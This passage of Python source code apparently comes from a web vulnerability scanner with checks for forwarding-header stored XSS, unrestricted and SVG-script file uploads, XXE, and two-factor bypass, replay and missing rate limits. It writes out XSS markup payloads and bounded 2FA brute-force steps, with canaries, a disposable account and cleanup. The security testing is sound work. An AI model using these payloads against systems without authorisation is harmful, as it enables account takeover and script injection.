                validator="xxe_entity_differential",
                request={"method": "POST", "url": ep.url,
                         "content_type": "application/xml"},
                response=proof,
                delta="internal entity canary expanded"
                      + ("; external resolution attempted"
                         if proof["external_attempted"] else ""))
            return

    # -- Forwarding-header stored reflection -------------------------------
    # Generic markup families, canary-parameterised. A single shape
    # is defeated by a sanitizer that strips that one tag, and
    # quoted shapes are invisible to a raw substring check when the
    # stored value returns inside JSON (quotes transport-escaped,
    # value verbatim once decoded). Sweep families, match decoded
    # JSON string values as well as raw bodies, attribute which
    # forwarding header is actually trusted, and verify cleanup by
    # re-reading after the clean overwrite (Wave55).
    _HEADER_FAMILIES = (
        ("svg-onload", "<svg/onload=alert({c})>"),
        ("img-onerror", "<img src=x onerror=alert({c})>"),
        ("iframe-javascript",
         '<iframe src="javascript:alert({c})"></iframe>'),
        ("details-ontoggle",
         "<details open ontoggle=alert({c})>x</details>"),
        ("math-script",
         "<math><mtext><script>alert({c})</script></mtext></math>"),
        ("input-autofocus", "<input autofocus onfocus=alert({c})>"),
    )
    _FORWARDING_HEADERS = ("True-Client-IP", "X-Forwarded-For",
                           "X-Real-IP", "Client-IP")

    @staticmethod
    def _payload_reflected(body: str, payload: str):
        """(reflected, raw, field): raw substring, or exact payload
        inside a decoded JSON string value (field = its key). An
        HTML-escaped stored value matches neither, correctly."""
        if payload and payload in (body or ""):
            return True, True, ""
        try:
            doc = json.loads(body or "")
        except (ValueError, TypeError):
            return False, False, ""
        stack = [(doc, "")]
        while stack:
            cur, field = stack.pop()
            if isinstance(cur, dict):
                stack.extend((v, str(k)) for k, v in cur.items())
            elif isinstance(cur, list):
                stack.extend((v, field) for v in cur)
            elif isinstance(cur, str) and payload in cur:
                return True, False, field
        return False, False, ""

    async def _check_header_reflection(self, session, endpoints, login,
                                       ident_a) -> None:
        """Client-IP forwarding headers carrying script markup, sent
        on the disposable account's own login, must not be stored
        and reflected unescaped by identity endpoints (the classic
        last-login-IP stored-XSS shape). Control reads first, then
        one poisoned login per generic markup family (writer
        endpoints included where the app stores login IP through
        them), read-back, clean overwrite, and a verification
        re-read that the canary is absent. Own account only."""
        if not ident_a.get("password"):
            return
        auth = self._auth_headers(ident_a)
        origin = "{0.scheme}://{0.netloc}".format(
            urlparse(self._get_target_url() or login.url))
        candidates: List[str] = []
        seen = set()

        def add(url: str) -> None:
            if url and url not in seen and "{" not in url:
                seen.add(url)
                candidates.append(url)

        for ep in endpoints:
            if ep.method in ("GET", None) and re.search(
                    r"whoami|profile|/me\b|account|last-?login|login-?ip",
                    ep.path, re.I):
                add(ep.url)
        parent = login.path.rsplit("/", 1)[0]
        for name in ("whoami", "profile", "me"):
            add(origin + parent + "/" + name)
        candidates = candidates[:6]
        if not candidates:
            return
        # Some apps store the login IP only when the frontend calls
        # a dedicated writer endpoint after login (save-login-ip
        # shape); poisoning the login POST alone never stores it
        # (Wave54 Juice live: 0 writer hits, no finding). Collect
        # discovered writers plus synthesized siblings.
        writers: List = []
        wseen = set()

        def add_writer(url: str, methods=("GET", "POST")) -> None:
            if url and url not in wseen and "{" not in url:
                wseen.add(url)
                writers.append([url, tuple(methods)])

        for ep in endpoints:
            if re.search(
                    r"(?:save|record|update|store|set)[-_]?login[-_]?ip"
                    r"|login[-_]?ip[-_]?(?:save|record|update)",
                    ep.path, re.I):
                add_writer(ep.url, (ep.method,) if ep.method in
                           ("GET", "POST", "PUT", "PATCH")
                           else ("GET", "POST"))
        grandparent = parent.rsplit("/", 1)[0]
        for base in (parent, grandparent):
            for name in ("saveLoginIp", "save-login-ip",
                         "record-login-ip"):
                add_writer(origin + base + "/" + name)
        writers = writers[:6]
        creds = _auth_payload(login.params, ident_a.get("username", ""),
                              ident_a["password"],
                              ident_a.get("email", ""))

        def token_of(body: str) -> str:
            try:
                parsed = json.loads(body or "")
                return str((parsed.get("authentication") or {})
                           .get("token") or parsed.get("token") or "")
            except Exception:
                return ""

        # Control reads: identity surface as-is, prune dead routes.
        live_candidates = []
        for url in candidates:
            status, _, _ = await self._req(
                session, "GET", url, headers=auth)
            if status not in (404, 405, 501):
                live_candidates.append(url)
        candidates = live_candidates or candidates

        async def attempt(family: str, template: str,
                          headers_to_poison) -> Dict[str, Any]:
            canary = "wrhdr" + _secrets.token_hex(5)
            payload = template.format(c=canary)
            poison = {**self._anon_headers(),
                      **{h: payload for h in headers_to_poison}}
            status, _, login_body = await self._req(
                session, "POST", login.url, headers=poison,
                json_body=creds)
            hit: Dict[str, Any] = {}
            writer_bodies = []
            cleanup_verified = True
            try:
                if status in (200, 201, 302, 303):
                    dead = set()
                    for wurl, wmethods in writers:
                        for wmethod in wmethods:
                            w_status, w_headers, w_body = \
                                await self._req(
                                    session, wmethod, wurl,
                                    headers={**auth, **poison},
                                    json_body={} if wmethod != "GET"
                                    else None)
                            writer_bodies.append(
                                (wurl, w_status, w_headers, w_body))
                            if w_status in (404, 405, 501):
                                dead.add((wurl, wmethod))
                    # Prune routes that do not exist so later
                    # families/attribution stay cheap; a 404 writer
                    # stored nothing.
                    writers[:] = [
                        [u, tuple(m for m in ms
                                  if (u, m) not in dead)]
                        for u, ms in writers]
                    writers[:] = [w for w in writers if w[1]]
                    reads = [(url, auth) for url in candidates]
                    token = token_of(login_body)
                    for round_no in range(2):
                        for url, hdrs in reads:
                            r_status, r_headers, body = \
                                await self._req(
                                    session, "GET", url, headers=hdrs)
                            found, raw, field = \
                                self._payload_reflected(body, payload)
                            if found:
                                hit = {"url": url, "status": r_status,
                                       "ctype": r_headers.get(
                                           "content-type", ""),
                                       "raw": raw, "field": field,
                                       "via": "identity"}
                                break
                        if hit or round_no:
                            break
                        # Identity endpoints may serve login
                        # metadata from the token cached at login,
                        # not the DB (Wave54 Juice): re-login clean
                        # so the fresh token carries the stored
                        # value, then re-read.
                        _, _, relogin_body = await self._req(
                            session, "POST", login.url,
                            headers=self._anon_headers(),
                            json_body=creds)
                        token = token_of(relogin_body) or token
                        if not token:
                            break
                        fresh = {**self._anon_headers(),
                                 **self._bearer(token)}
                        reads = [(url, fresh) for url in candidates]
                    if not hit:
                        for wurl, w_status, w_headers, w_body in \
                                writer_bodies:
                            found, raw, field = \
                                self._payload_reflected(w_body, payload)
                            if found:
                                hit = {"url": wurl, "status": w_status,
                                       "ctype": w_headers.get(
                                           "content-type", ""),
                                       "raw": raw, "field": field,
                                       "via": "writer"}
                                break
                    if not hit:
                        found, raw, field = self._payload_reflected(
                            login_body, payload)
                        if found:
                            hit = {"url": login.url, "status": status,
                                   "ctype": "", "raw": raw,
                                   "field": field, "via": "login"}
            finally:
                # Clean overwrite (writers first, then a clean
                # login so any token-cached copy is refreshed),
                # then verify the canary is absent on re-read.
                clean_bodies = []
                for wurl, wmethods in writers:
                    for wmethod in wmethods:
                        _, _, w_body = await self._req(
                            session, wmethod, wurl, headers=auth,
                            json_body={} if wmethod != "GET"
                            else None)
                        clean_bodies.append(w_body)
                clean_status, _, clean_body = await self._req(
                    session, "POST", login.url,
                    headers=self._anon_headers(), json_body=creds)
                verify_headers = auth
                clean_token = token_of(clean_body)
                if clean_token:
                    verify_headers = {**self._anon_headers(),
                                      **self._bearer(clean_token)}
                for url in candidates:
                    _, _, body = await self._req(
                        session, "GET", url, headers=verify_headers)
                    clean_bodies.append(body)
                cleanup_verified = all(
                    canary not in (b or "") for b in clean_bodies)
                if status in (200, 201, 302, 303) and clean_status \
                        not in (200, 201, 302, 303):
                    cleanup_verified = False
            return {"family": family, "login_status": status,
                    "hit": hit, "cleanup_verified": cleanup_verified}

        survived: List[str] = []
        templates = dict(self._HEADER_FAMILIES)
        primary: Dict[str, Any] = {}
        primary_login_status = 0
        cleanup_verified = True
        for family, template in self._HEADER_FAMILIES:
            result = await attempt(family, template,
                                   self._FORWARDING_HEADERS)
            cleanup_verified = cleanup_verified and \
                result["cleanup_verified"]
            if result["hit"]:
                survived.append(family)
                hit = result["hit"]
                html_raw = hit["raw"] and "html" in hit["ctype"]
                if not primary or (html_raw and not (
                        primary["raw"]
                        and "html" in primary["ctype"])):
                    primary = hit
                    primary_login_status = result["login_status"]
            if result["login_status"] == 0:
                break  # target unreachable; more families won't help
        if not survived:
            if not cleanup_verified:
                self._residue_ledger.append({
                    "kind": "header_reflection_stored_value",
                    "object_id": ident_a.get("user_id"),
                    "outcome": "cleanup_unverified_canary_may_persist",
                    "attempts": [],
                    "verified": False})
            return
        # Attribute: which forwarding header(s) are actually
        # trusted, using a family already proven to survive.
        trusted: List[str] = []
        for header in self._FORWARDING_HEADERS:
            result = await attempt(survived[0],
                                   templates[survived[0]], (header,))
            cleanup_verified = cleanup_verified and \
                result["cleanup_verified"]
            if result["hit"]:
                trusted.append(header)
        if not cleanup_verified:
            self._residue_ledger.append({
                "kind": "header_reflection_stored_value",
                "object_id": ident_a.get("user_id"),
                "outcome": "cleanup_unverified_canary_may_persist",
                "attempts": [],
                "verified": False})
        html = primary["raw"] and "html" in primary["ctype"]
        self._proof_finding(
            title=("Forwarding-header markup stored and reflected "
                   f"unescaped: {urlparse(primary['url']).path}"),
            description=(
                "Logins for the scanner's disposable account "
                "carried script markup in client-IP forwarding "
                "headers; the value was stored and reflected "
                "unescaped by "
                f"{urlparse(primary['url']).path} (HTTP "
                f"{primary['status']}, Content-Type: "
                f"{primary['ctype'] or 'n/a'}"
                + (f", field {primary['field']}"
                   if primary["field"] else "")
                + f"), absent in the pre-login control read. "
                f"Markup families surviving verbatim: "
                f"{', '.join(survived)}. Trusted forwarding "
                f"header(s): {', '.join(trusted) or 'unattributed'}"
                ". Forwarding headers are attacker-controlled "
                "unless a trusted proxy strips them; storing/"
                "rendering them unescaped is stored XSS in any "
                "view that displays login metadata. "
                + ("A clean overwrite was issued and the canary "
                   "verified absent on re-read."
                   if cleanup_verified else
                   "A clean overwrite was issued but the canary "
                   "could NOT be verified absent on re-read; see "
                   "residue ledger.")),
            evidence=(
                "control GET identity endpoints -> canary absent\n"
                f"POST {login.path} with forwarding-header markup "
                f"-> HTTP {primary_login_status}\n"
                f"families survived verbatim: {', '.join(survived)}\n"
                f"trusted header(s): "
                f"{', '.join(trusted) or 'unattributed'}\n"
                f"GET {urlparse(primary['url']).path} -> HTTP "
                f"{primary['status']}, markup reflected unescaped"
                f" via {primary['via']}\n"
                + ("clean overwrite issued; canary absent on "
                   "verification re-read" if cleanup_verified else
                   "clean overwrite issued; canary NOT verified "
                   "absent (residue ledger)")),
            url=primary["url"],
            remediation="Validate forwarding-header values as IP "
                        "addresses before storing, only trust them "
                        "from known proxies, and escape login "
                        "metadata on render.",
            cwe="CWE-79", check_id="header_reflection_stored_xss",
            validator="header_reflection_differential",
            request={"method": "POST", "url": login.url,
                     "headers": list(self._FORWARDING_HEADERS),
                     "families_tested": [f for f, _ in
                                         self._HEADER_FAMILIES]},
            response={"login_status": primary_login_status,
                      "reflect_status": primary["status"],
                      "reflect_content_type": primary["ctype"],
                      "reflect_via": primary["via"],
                      "reflect_field": primary["field"],
                      "families_survived": survived,
                      "trusted_headers": trusted,
                      "cleanup_verified": cleanup_verified},
            delta="forwarding-header canary stored/reflected unescaped",
            confidence="VERIFIED" if html else "LIKELY")

    # -- File upload + XXE via upload ---------------------------------------
    async def _check_upload(self, session, endpoints, ident_a) -> None:
        auth = self._auth_headers(ident_a)
        target = self._get_target_url() or ""
        origin = "{0.scheme}://{0.netloc}".format(urlparse(target))
        candidates: List[str] = []
        seen = set()

        def add(url: str) -> None:
            if url and url not in seen and "{" not in url:
                seen.add(url)
                candidates.append(url)

        prefixes = {""}
        for ep in endpoints:
            segs = [x for x in ep.path.split("/") if x]
            if segs and segs[0].lower() in ("rest", "api", "v1", "v2"):
                prefixes.add("/" + segs[0])
            if ep.method in ("POST", "PUT") and any(
                    x in ep.path.lower() for x in _UPLOAD_SEGMENTS):
                add(ep.url)
        for prefix in sorted(prefixes):
            for name in ("file-upload", "upload", "uploads",
                         "file/upload", "files/upload"):
                add(origin + prefix + "/" + name)
        canary = "wr-upload-" + _secrets.token_hex(6)
        boundary = "----wr" + _secrets.token_hex(8)

        def multipart(filename: str, content: bytes,
                      field: str = "file",
                      part_ctype: str = "application/octet-stream"
                      ) -> bytes:
            head = (f"--{boundary}\r\n"
                    f'Content-Disposition: form-data; name="{field}"; '
                    f'filename="{filename}"\r\n'
                    f"Content-Type: {part_ctype}\r\n\r\n")
            return (head.encode() + content
                    + f"\r\n--{boundary}--\r\n".encode())

        async def upload(url: str, filename: str, content: bytes,
                         part_ctype: str = "application/octet-stream"):
            return await self._req_raw(
                session, "POST", url, headers=auth,
                data=multipart(filename, content,
                               part_ctype=part_ctype),
                content_type=f"multipart/form-data; boundary={boundary}")

        def upload_locations(body: str, headers: Dict[str, str],
                             filename: str) -> List[str]:
            """Retrieval candidates: response-declared locations
            (Location header, any JSON string naming the file or a
            path), then generic upload-serving prefixes. SPA
            fallbacks cannot false-positive: retrieval requires the
            canary (and active markers) in the body."""
            locations: List[str] = []
            loc = (headers or {}).get("location", "")
            if loc:
                locations.append(loc)
            try:
                stack = [json.loads(body or "{}")]
                while stack:
                    cur = stack.pop()
                    if isinstance(cur, dict):
                        stack.extend(cur.values())
                    elif isinstance(cur, list):
                        stack.extend(cur)
                    elif isinstance(cur, str) and (
                            filename in cur or cur.startswith("/")
                            or "://" in cur):
                        locations.append(cur)
            except ValueError:
                pass
            parent = urlparse(upload_url).path.rsplit("/", 1)[0]
            for prefix in ("/uploads", "/uploads/complaints",
                           "/upload", "/files", "/complaints",
                           "/media", "/images/uploads",
                           "/static/uploads",
                           "/assets/public/images/uploads",
                           parent + "/uploads"):
                locations.append(f"{prefix}/{filename}")
            seen_loc, out = set(), []
            for item in locations:
                if item not in seen_loc:
                    seen_loc.add(item)
                    out.append(item)
            return out[:14]

        async def retrieve(locations, markers):
            """GET candidates anon first, then authenticated --
            auth-only retrieval is still stored active content for
            a logged-in victim. Returns dict or {}."""
            for use_auth in (False, True):
                hdrs = auth if use_auth else self._anon_headers()
                for loc in locations:
                    url = urljoin(origin + "/", loc)
                    if urlparse(url).netloc != urlparse(origin).netloc:
                        continue
                    r_status, r_headers, r_body = await self._req(
                        session, "GET", url, headers=hdrs)
                    if r_status == 200 and canary in r_body and any(
                            m in r_body.lower() for m in markers):
                        return {"url": url, "status": r_status,
                                "ctype": r_headers.get(
                                    "content-type", ""),
                                "disp": r_headers.get(
                                    "content-disposition", ""),
                                "auth": use_auth}
            return {}

        upload_url = None
        benign_status = 0
        for url in candidates[:14]:
            status, _, body = await upload(
                url, f"{canary}.txt", f"benign {canary}".encode())
            if status in (200, 201, 204):
                upload_url, benign_status = url, status
                break
            # A type/size rejection still proves an upload handler.
            if status in (400, 413, 415, 422) and re.search(
                    r"file|upload|type|extension|size", body, re.I):
                upload_url, benign_status = url, status
                break
        if upload_url is None:
            return
        path = urlparse(upload_url).path
        # Dangerous type: HTML canary, then retrieval.
        html_name = f"{canary}.html"
        html_status, html_headers, html_body = await upload(
            upload_url, html_name,
            f"<html><body>{canary}</body></html>".encode())
        retrieved_url, retrieved_status, retrieved_ctype = "", 0, ""
        retrieved_auth = False
        if html_status in (200, 201, 204):
            got = await retrieve(
                upload_locations(html_body, html_headers, html_name),
                ("<html", "<body"))
            if got:
                retrieved_url, retrieved_status = got["url"], got["status"]
                retrieved_ctype, retrieved_auth = got["ctype"], got["auth"]
            if retrieved_url:
                self._proof_finding(
                    title=f"Unrestricted file upload (HTML retrievable): {path}",
                    description=(
                        f"POST {path} accepted an .html canary file and "
                        "it is retrievable over HTTP with its content "
                        f"intact (Content-Type: {retrieved_ctype or 'n/a'}"
                        "). Uploaded active content can be served to "
                        "victims (stored XSS / content spoofing); "
                        "executable types may also be accepted."),
                    evidence=(
                        f"POST {path} benign .txt -> HTTP {benign_status}\n"
                        f"POST {path} .html canary -> HTTP {html_status}\n"
                        f"GET uploaded file -> HTTP {retrieved_status}, "
                        "canary present"),
                    url=upload_url,
                    remediation="Allowlist file types by content, store "
                                "uploads outside the web root with "
                                "random names, and serve them with a "
                                "safe Content-Type / "
                                "Content-Disposition: attachment.",
                    cwe="CWE-434", check_id="upload_unrestricted_type",
                    validator="upload_canary_retrieval",
                    request={"method": "POST", "url": upload_url,
                             "filename": "<canary>.html"},
                    response={"benign_status": benign_status,
                              "html_status": html_status,
                              "retrieved_status": retrieved_status,
                              "retrieved_content_type": retrieved_ctype,
                              "retrieval_auth": retrieved_auth},
                    delta="HTML canary accepted and retrievable")
            else:
                self._proof_finding(
                    title=f"File upload accepts HTML type: {path}",
                    description=(
                        f"POST {path} accepted an .html canary file "
                        f"(HTTP {html_status}) but retrieval could not "
                        "be confirmed, so impact is unproven."),
                    evidence=f"POST {path} .html canary -> "
                             f"HTTP {html_status}",
                    url=upload_url,
                    remediation="Allowlist file types by content "
                                "server-side.",
                    cwe="CWE-434", check_id="upload_unrestricted_type",
                    validator="upload_canary_retrieval",
                    request={"method": "POST", "url": upload_url,
                             "filename": "<canary>.html"},
                    response={"html_status": html_status,
                              "retrieved": False},
                    delta="HTML accepted, retrieval unconfirmed",
                    confidence="LIKELY", severity=Severity.MEDIUM)
        # SVG script upload: image types are often allowlisted
        # while SVG is active XML -- an embedded script served back
        # intact as image/svg+xml is stored XSS even when .html is
        # rejected. Retrieval + content-type decide the tier.
        svg_name = f"{canary}.svg"
        # Script + event-handler markers: a sanitizer may strip
        # one and keep the other; either intact is active content.
        svg_content = (
            f'<?xml version="1.0" encoding="UTF-8"?>'
            f'<svg xmlns="http://www.w3.org/2000/svg" width="1" '
            f'height="1" onload="alert(\'{canary}\')">'
            f'<script>alert("{canary}")</script></svg>').encode()
        svg_status, svg_headers, svg_body = await upload(
            upload_url, svg_name, svg_content)
        if svg_status not in (200, 201, 204):
            # Part Content-Type validation is common for image
            # uploads: octet-stream SVG rejected, image/svg+xml
            # accepted (Wave55 twin). Retry once, correctly typed.
            svg_status, svg_headers, svg_body = await upload(
                upload_url, svg_name, svg_content,
                part_ctype="image/svg+xml")
        if svg_status in (200, 201, 204):
            got = await retrieve(
                upload_locations(svg_body, svg_headers, svg_name),
                ("<script", "onload"))
            svg_url = got.get("url", "")
            svg_rstatus = got.get("status", 0)
            svg_ctype = got.get("ctype", "")
            svg_disp = got.get("disp", "")
            svg_auth = got.get("auth", False)
            active = (svg_url and "attachment" not in svg_disp.lower()
                      and any(t in svg_ctype for t in
                              ("svg", "xml", "html")))
            if active:
                self._proof_finding(
                    title=f"SVG script upload served as active content: {path}",
                    description=(
                        f"POST {path} accepted an SVG canary with an "
                        "embedded script and serves it back intact "
                        f"(Content-Type: {svg_ctype}). SVG is active "
                        "XML: opening the uploaded image executes "
                        "script in the application's origin (stored "
                        "XSS), even where .html uploads are rejected."),
                    evidence=(
                        f"POST {path} .svg script canary -> "
                        f"HTTP {svg_status}\n"
                        f"GET uploaded SVG -> HTTP {svg_rstatus}, "
                        "script canary intact"),
                    url=upload_url,
                    remediation="Sanitize SVG uploads (strip script/"
                                "event handlers) or serve them as "
                                "attachments from a separate origin "
                                "with a restrictive CSP.",
                    cwe="CWE-79", check_id="upload_svg_script",
                    validator="upload_canary_retrieval",
                    request={"method": "POST", "url": upload_url,
                             "filename": "<canary>.svg"},
                    response={"svg_status": svg_status,
                              "retrieved_status": svg_rstatus,
                              "retrieved_content_type": svg_ctype,
                              "retrieval_auth": svg_auth,
                              "retrieved_path": urlparse(svg_url).path},
                    delta="SVG script canary accepted and retrievable "
                          "as active content")
            else:
                self._proof_finding(
                    title=f"File upload accepts SVG with embedded script: {path}",
                    description=(
                        f"POST {path} accepted an SVG canary with an "
                        f"embedded script (HTTP {svg_status}) but "
                        "active-content retrieval could not be "
                        "confirmed, so impact is unproven."),
                    evidence=f"POST {path} .svg script canary -> "
                             f"HTTP {svg_status}",
                    url=upload_url,
                    remediation="Sanitize SVG uploads server-side; "
                                "strip script and event handlers.",
                    cwe="CWE-79", check_id="upload_svg_script",
                    validator="upload_canary_retrieval",
                    request={"method": "POST", "url": upload_url,
                             "filename": "<canary>.svg"},
                    response={"svg_status": svg_status,
                              "retrieved": bool(svg_url),
                              "retrieved_content_type": svg_ctype,
                              "retrieval_auth": svg_auth},
                    delta="SVG script accepted, active retrieval "
                          "unconfirmed",
                    confidence="LIKELY", severity=Severity.MEDIUM)
        # XXE via XML upload.
        async def send_xml(body_text: str):
            status, _, resp_body = await upload(
                upload_url, f"{canary}.xml", body_text.encode())
            return status, resp_body

        proof = await self._xxe_probe(session, send_xml)
        if proof:
            self._proof_finding(
                title=f"XXE via XML file upload: {path}",
                description=(
                    f"XML uploaded to {path} is parsed with DTD entity "
                    "expansion: an internal-entity canary was reflected"
                    + (" and external resolution was attempted against "
                       "a nonexistent canary path (no real file read)."
                       if proof["external_attempted"] else ".")),
                evidence=(
                    f"POST {path} benign XML file -> "
                    f"HTTP {proof['benign_status']}\n"
                    f"POST {path} internal-entity XML -> "
                    f"HTTP {proof['internal_status']}, canary reflected\n"
                    f"POST {path} external-entity XML -> "
                    f"HTTP {proof['external_status']}"),
                url=upload_url,
                remediation="Disable DTD/external entities in the XML "
                            "parser; reject XML uploads unless required.",
                cwe="CWE-611", check_id="xxe_xml_upload",
                validator="xxe_entity_differential",
                request={"method": "POST", "url": upload_url,
                         "filename": "<canary>.xml"},
                response=proof,
                delta="uploaded XML entity canary expanded")
        # Oversize: bounded 200KB probe (not a DoS attempt).
        big_status, _, _ = await upload(
            upload_url, f"{canary}-big.txt", b"A" * 200_000)
        if big_status in (200, 201, 204):
            self._proof_finding(
                title=f"File upload size limit not enforced at 200KB: {path}",
                description=(
                    f"POST {path} accepted a 200KB file. If the "
                    "application advertises or expects a smaller limit "
                    "(common for avatars/complaint attachments), the "
                    "limit is not enforced server-side; unbounded "
                    "uploads enable storage exhaustion."),
                evidence=f"POST {path} 200KB .txt -> HTTP {big_status}",
                url=upload_url,
                remediation="Enforce a server-side maximum upload size "
                            "appropriate to the feature.",
                cwe="CWE-400", check_id="upload_size_unenforced",
                validator="upload_size_probe",
                request={"method": "POST", "url": upload_url,
                         "size_bytes": 200_000},
                response={"status": big_status},
                delta="200KB upload accepted",
                confidence="LIKELY", severity=Severity.MEDIUM)

    # -- Two-factor authentication ------------------------------------------
    async def _check_two_factor(self, session, endpoints, login,
                                ident_a) -> None:
        auth = self._auth_headers(ident_a)
        eps: Dict[str, _Endpoint] = {}
        for ep in endpoints:
            segs = [x.lower() for x in ep.path.split("/") if x]
            if not any(x in _TWO_FACTOR_SEGMENTS for x in segs):
                continue
            for action in ("setup", "verify", "disable", "status"):
                if action in segs and action not in eps:
                    eps[action] = ep
        if "setup" not in eps or login is None:
            self._log(f"2FA skipped: endpoints={sorted(eps)}")
            return
        password = ident_a["password"]
        secret = setup_token = None
        if "status" in eps:
            _, _, body = await self._req(
                session, "GET", eps["status"].url, headers=auth)
            if re.search(r'"(?:setup|enabled|twoFactor|mfa)"\s*:\s*true',
                         body or ""):
                return  # already enabled: never touch existing 2FA
            # Status-first enrollment: some apps disclose the TOTP
            # secret + a signed setupToken from the status endpoint
            # itself and require password+setupToken+initialToken in
            # a single setup call (a password-only setup POST is
            # rejected). Harvest both here when present.
            try:
                data = json.loads(body or "{}")
            except ValueError:
                data = {}
            if isinstance(data, dict):
                secret = _find_key_recursive(
                    data, {"secret", "totpsecret", "otpsecret",
                           "totp_secret"})
                setup_token = _find_key_recursive(
                    data, {"setuptoken", "setup_token"})
        if not (isinstance(secret, str) and secret):
            status, _, body = await self._req(
                session, "POST", eps["setup"].url, headers=auth,
                json_body={"password": password})
            if status not in (200, 201):
                self._log(f"2FA setup rejected: HTTP {status}")
                return
            try:
                data = json.loads(body or "{}")
            except ValueError:
                return
            secret = _find_key_recursive(
                data, {"secret", "totpsecret", "otpsecret", "totp_secret"})
            setup_token = _find_key_recursive(
                data, {"setuptoken", "setup_token", "token"})
            if not isinstance(secret, str) or not secret:
                self._log("2FA setup returned no TOTP secret field")
                return
        try:
            code = _totp_code(secret)
        except Exception:
            return
        confirm = {"password": password, "initialToken": code,
                   "totpToken": code, "token": code, "code": code}
        if isinstance(setup_token, str) and setup_token:
            confirm["setupToken"] = setup_token
        status, _, _ = await self._req(
            session, "POST", eps["setup"].url, headers=auth,
            json_body=confirm)
        if status not in (200, 201, 204):
            self._log(f"2FA confirm rejected: HTTP {status}")
            return
        # 2FA now enabled on the disposable account. Fresh login must
        # demand the second factor; cleanup (disable) runs regardless.
        fresh_token, login_body = await self._login_isolated(
            login, ident_a["username"], password, ident_a["email"])
        tmp_token = ""
        try:
            parsed = json.loads(login_body or "{}")
            found = _find_key_recursive(
                parsed, {"tmptoken", "tmp_token", "temporarytoken"})
            tmp_token = found if isinstance(found, str) else ""
        except ValueError:
            pass
        profile = self._find_profile(endpoints)
        bypass = ""
        verify_statuses: Dict[str, int] = {}
        if fresh_token and not tmp_token:
            # Full token issued despite enabled 2FA. Confirm it works.
            if profile is not None:
                p_status, _, _ = await self._req(
                    session, "GET", profile.url,
                    headers={**self._anon_headers(),
                             **self._bearer(fresh_token)})
                if p_status == 200:
                    bypass = "not_enforced"
            else:
                bypass = "not_enforced"
        replay = False
        rate_statuses: List[int] = []
        rate_correct_status = 0
        if tmp_token and "verify" in eps and not bypass:
            async def verify(tmp, attempt):
                return await self._req(
                    session, "POST", eps["verify"].url,
                    headers=self._anon_headers(),
                    json_body={"tmpToken": tmp, "totpToken": attempt,
                               "token": attempt, "code": attempt})

            def wrong_code():
                return "000000" if _totp_code(secret) != "000000" \
                    else "111111"

            for label, attempt in (("empty", ""), ("wrong", wrong_code())):
                v_status, _, v_body = await verify(tmp_token, attempt)
                verify_statuses[label] = v_status
                if v_status in (200, 201) and extract_token(v_body):
                    bypass = f"verify_accepts_{label}"
                    fresh_token = extract_token(v_body)
                    break
            if not bypass:
                # Token-type confusion: a setup token or a full
                # session token must not double as the tmpToken.
                for label, tmp in (
                        ("setup_token_as_tmp", setup_token),
                        ("full_token_as_tmp", ident_a.get("token"))):
                    if not isinstance(tmp, str) or not tmp \
                            or tmp == tmp_token:
                        continue
                    v_status, _, v_body = await verify(
                        tmp, _totp_code(secret))
                    verify_statuses[label] = v_status
                    if v_status in (200, 201) and extract_token(v_body):
                        bypass = label
                        fresh_token = extract_token(v_body)
                        break
            if not bypass:
                # Positive control: correct code completes login.
                code_now = _totp_code(secret)
                v_status, _, v_body = await verify(tmp_token, code_now)
                verify_statuses["correct"] = v_status
                if extract_token(v_body):
                    fresh_token = extract_token(v_body)
                    # Replay: the same tmpToken + code must be
                    # single-use; a second full token is a replay.
                    r_status, _, r_body = await verify(
                        tmp_token, code_now)
                    verify_statuses["replay"] = r_status
                    replay = bool(r_status in (200, 201)
                                  and extract_token(r_body))
                    if replay:
                        fresh_token = extract_token(r_body)
                # Rate limit: bounded wrong-code burst on a fresh
                # tmpToken (authorized, disposable account only).
                # Stop at the first throttling response; if ten
                # wrong codes draw no 429/lockout and the correct
                # code still completes, verify is unthrottled.
                _, login_body2 = await self._login_isolated(
                    login, ident_a["username"], password,
                    ident_a["email"])
                tmp2 = ""
                try:
                    found = _find_key_recursive(
                        json.loads(login_body2 or "{}"),
                        {"tmptoken", "tmp_token", "temporarytoken"})
                    tmp2 = found if isinstance(found, str) else ""
                except ValueError:
                    pass
                if tmp2:
                    for _ in range(10):
                        v_status, _, _ = await verify(
                            tmp2, wrong_code())
                        rate_statuses.append(v_status)
                        if v_status == 429:
                            break
                    if 429 not in rate_statuses:
                        v_status, _, v_body = await verify(
                            tmp2, _totp_code(secret))
                        rate_correct_status = v_status
                        if extract_token(v_body):
                            fresh_token = extract_token(v_body)
        # Cleanup: disable 2FA on the disposable account.
        disable_status = 0
        if "disable" in eps:
            for token in (fresh_token, ident_a["token"]):
                if not token:
                    continue
                disable_status, _, _ = await self._req(
                    session, "POST", eps["disable"].url,
                    headers={**self._anon_headers(),
                             **self._bearer(token)},
                    json_body={"password": password,
                               "totpToken": _totp_code(secret),
                               "token": _totp_code(secret)})
                if disable_status in (200, 201, 204):
                    break
        if replay:
            self._proof_finding(
                title=f"Two-factor verify replay (tmpToken + code "
                      f"reusable): {eps['verify'].path}",
                description=(
                    "2FA was enrolled on a disposable account (secret "
                    "in-memory only). The same tmpToken and TOTP code "
                    "completed the second-factor step twice, issuing "
                    "a full session token both times; neither the "
                    "tmpToken nor the code is single-use, so a captured "
                    "pair can be replayed inside its validity window. "
                    f"2FA was disabled afterwards (HTTP "
                    f"{disable_status})."),
                evidence=(
                    f"POST {eps['verify'].path} correct code -> "
                    f"HTTP {verify_statuses.get('correct')}, token\n"
                    f"POST {eps['verify'].path} same tmpToken+code "
                    f"again -> HTTP {verify_statuses.get('replay')}, "
                    "token"),
                url=eps["verify"].url,
                remediation="Invalidate the tmpToken after first use "
                            "and reject reuse of a TOTP code within "
                            "its window (track last accepted counter).",
                cwe="CWE-308", check_id="two_factor_replay",
                validator="two_factor_enrollment_differential",
                request={"method": "POST", "url": eps["verify"].url,
                         "identity": "disposable account, replayed "
                                     "tmpToken+code (redacted)"},
                response={"verify_statuses": verify_statuses,
                          "disable_status": disable_status},
                delta="same tmpToken+code issued two full tokens",
                severity=Severity.HIGH)
        if len(rate_statuses) >= 10 and 429 not in rate_statuses \
                and rate_correct_status in (200, 201):
            self._proof_finding(
                title=f"Two-factor verify not rate-limited: "
                      f"{eps['verify'].path}",
                description=(
                    "Ten consecutive wrong TOTP codes against a fresh "
                    "tmpToken on a disposable account drew no 429 or "
                    "lockout, and the correct code still completed "
                    "login immediately afterwards. A 6-digit code "
                    "space is brute-forceable online without "
                    "throttling. 2FA was disabled afterwards (HTTP "
                    f"{disable_status})."),
                evidence=(
                    f"POST {eps['verify'].path} wrong code x10 -> "
                    f"{rate_statuses}\n"
